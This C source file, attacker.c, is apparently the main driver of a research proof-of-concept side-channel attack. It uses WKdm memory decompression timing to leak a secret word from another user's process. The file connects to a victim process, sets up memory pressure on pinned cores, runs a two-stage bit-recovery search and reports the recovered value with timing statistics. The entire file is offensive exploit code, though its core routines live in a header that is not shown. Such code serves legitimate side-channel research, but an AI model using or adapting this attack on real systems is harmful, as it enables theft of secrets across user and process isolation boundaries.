/* attacker.c - Cross-UID WKdm decompression-oracle attacker.
 *
 * Mirrors the orchestration shape of compression-side attacker.c. The victim
 * page address is passed on the command line (printed as VICTIM_PAGE=0x... by
 * victim.c) since proc_pidinfo is not available cross-UID; otherwise the flow
 * is the same: connect, set up pressure, run Stage 1, run Stage 2.
 */

#include "attack.h"

int main(int argc, char** argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);
  uint64_t attack_start = now_ns();

  int verbose             = ENV_INT("WKDM_VERBOSE",            0);
  int retries             = ENV_INT("WKDM_ATTACK_RETRIES",     ATTACK_DEFAULT_RETRIES);
  int decision_margin     = ENV_INT("WKDM_ATTACK_MARGIN",      ATTACK_CLASSIFY_MARGIN);
  int pressure_margin_mb  = ENV_INT("WKDM_PRESSURE_MARGIN_MB", ATTACK_PRESSURE_MARGIN_MB);
  int pressure_window_pct = ENV_INT("WKDM_CHURN_WINDOW_PCT",   ATTACK_CHURN_WINDOW_PCT);
  int pressure_workers    = ENV_INT("WKDM_CHURN_WORKERS",      ATTACK_CHURN_WORKERS);
  int cold_alloc_mb       = ENV_INT("WKDM_COLD_ALLOC_MB",      ATTACK_COLD_ALLOC_MB);
  int stage1_only        = ENV_INT("WKDM_STAGE1_ONLY",        0);
  int comp_detect_ms      = ENV_INT("WKDM_COMP_DETECT_MS",     ATTACK_COMP_DETECT_MS_DEFAULT);
  uint64_t comp_wait_ns   = (uint64_t)comp_detect_ms * 1000000ULL;

  if (argc != 2 && argc != 4) {
    LOG_ERROR("Usage: %s <victim_page_addr_hex> [scan_lo_upper22 scan_hi_upper22]\n", argv[0]);
    LOG_ERROR("  victim prints VICTIM_PAGE=0x... at startup\n");
    return 1;
  }

  uint64_t victim_addr = strtoull(argv[1], NULL, 0);
  if (victim_addr == 0) {
    LOG_ERROR("FATAL: invalid victim page address\n");
    return 1;
  }

  uint32_t scan_lo = 0;
  uint32_t scan_hi = (1u << 22) - 1u;
  if (argc == 4) {
    scan_lo = (uint32_t)strtoul(argv[2], NULL, 0);
    scan_hi = (uint32_t)strtoul(argv[3], NULL, 0);
    if (scan_lo > scan_hi || scan_hi > (1u << 22) - 1u) {
      LOG_ERROR("FATAL: invalid scan bounds\n");
      return 1;
    }
  }

  attack_set_verbose(verbose);

  LOG_PHASE("Attacker start (decomp oracle)\n");
  LOG_INFO("Victim page: 0x%llx\n", (unsigned long long)victim_addr);
  LOG_INFO("Socket path: %s\n", DEFAULT_SOCKET_PATH);
  LOG_INFO("Retries per probe: %d\n", retries);
  LOG_INFO("Decision margin: %d\n", decision_margin);
  LOG_INFO("Compression detect timeout: %d ms\n", comp_detect_ms);
  LOG_INFO("Stage 1 scan range: upper22=0x%06X..0x%06X\n", scan_lo, scan_hi);
  fprintf(stderr, "\n");

  pressure_t pressure;
  stage1_result_t stage1;
  stage2_result_t stage2;

  LOG_PHASE("Connecting to victim...\n");
  int sock_fd = attacker_connect(DEFAULT_SOCKET_PATH);
  if (sock_fd < 0) {
    LOG_ERROR("FATAL: cannot connect to %s\n", DEFAULT_SOCKET_PATH);
    return 1;
  }
  LOG_INFO("Connected.\n");

  attack_ctx_t ctx = {
    .sock_fd = sock_fd,
  };

  LOG_PHASE("Setting up memory pressure...\n");
  pin_perf_core(ATTACK_ATTACKER_CORE_TAG);

  LOG_INFO("Pressure setup: margin=%dMB window=%d%% workers=%d cold=%dMB churn-core-tags=%d..%d\n",
           pressure_margin_mb, pressure_window_pct, pressure_workers, cold_alloc_mb,
           ATTACK_CHURN_CORE_TAG_BASE, ATTACK_CHURN_CORE_TAG_BASE + pressure_workers - 1);

  uint64_t pressure_start = now_ns();
  uint64_t phys = get_phys_mem();
  if (setup_pressure_decompression(&pressure, phys, pressure_margin_mb, pressure_window_pct,
                                   pressure_workers, ATTACK_CHURN_CORE_TAG_BASE, cold_alloc_mb) < 0) {
    LOG_ERROR("FATAL: pressure setup failed\n");
    return 1;
  }
  double pressure_setup_s = (double)(now_ns() - pressure_start) / 1e9;

  LOG_PHASE("Running Stage 1 (upper 23 bits)...\n");
  if (run_stage1(&ctx, &pressure, retries, decision_margin, scan_lo, scan_hi,
                 comp_wait_ns, &stage1) < 0) {
    LOG_ERROR("Stage 1 failed: no match after %d groups\n", stage1.groups_tested);
    return 1;
  }
  double stage1_total_s = stage1.stats.calibration_s + stage1.stats.elapsed_s;
  LOG_INFO("Stage 1 complete: upper=0x%08X bit9=%d (%d groups, %d candidates, %.1fs)\n",
           stage1.recovered_upper, stage1.recovered_bit9,
           stage1.groups_tested, stage1.stats.candidates_tested, stage1_total_s);

  if (stage1_only) {
    LOG_RESULT("\nStage 1 recovered: upper=0x%08X bit9=%d\n",
               stage1.recovered_upper, stage1.recovered_bit9);
    LOG_RESULT("Stage 1 calibration: %.2fs\n", stage1.stats.calibration_s);
    LOG_RESULT("Stage 1 search: %d groups (%d cands) in %.1fs\n",
               stage1.groups_tested, stage1.stats.candidates_tested, stage1.stats.elapsed_s);
    LOG_RESULT("Pressure setup: %.2fs\n", pressure_setup_s);
    LOG_RESULT("Wall time: %.2fs\n", (double)(now_ns() - attack_start) / 1e9);
    return 0;
  }

  LOG_PHASE("Running Stage 2 (lower 9 bits)...\n");
  int stage2_rc = run_stage2(&ctx, &pressure, retries, decision_margin,
                             stage1.recovered_upper, stage1.recovered_bit9,
                             comp_wait_ns, &stage2);
  if (stage2_rc < 0 && wkdm_total_packets(&stage2.calibration.counts) == 0) {
    LOG_ERROR("No suitable filler configuration found\n");
    return 1;
  }
  double stage2_total_s = stage2.stats.calibration_s + stage2.stats.elapsed_s;

  LOG_RESULT("\n");
  if (stage2.found) {
    LOG_RESULT("Recovered: 0x%08X\n", stage2.recovered_word);
  } else {
    LOG_RESULT("Stage 2 exhausted: no match among %d candidates (upper=0x%08X bit9=%d)\n",
               stage2.stats.candidates_tested, stage1.recovered_upper, stage1.recovered_bit9);
  }
  LOG_RESULT("Stage 1 calibration: %.2fs\n", stage1.stats.calibration_s);
  LOG_RESULT("Stage 1 search: %d candidates in %.1fs (%.1f/sec)\n", stage1.stats.candidates_tested,
             stage1.stats.elapsed_s, stage1.stats.candidates_tested / stage1.stats.elapsed_s);
  LOG_RESULT("Stage 2 calibration: %.2fs\n", stage2.stats.calibration_s);
  LOG_RESULT("Stage 2 search: %d candidates in %.1fs (%.1f/sec)\n", stage2.stats.candidates_tested,
             stage2.stats.elapsed_s, stage2.stats.candidates_tested / stage2.stats.elapsed_s);
  LOG_RESULT("Pressure setup: %.2fs\n", pressure_setup_s);
  LOG_RESULT("Measured stages total: %.2fs\n", stage1_total_s + stage2_total_s);
  LOG_RESULT("Wall time: %.2fs\n", (double)(now_ns() - attack_start) / 1e9);

  LOG_PHASE("Attacker finished.\n");
  return 0;
}
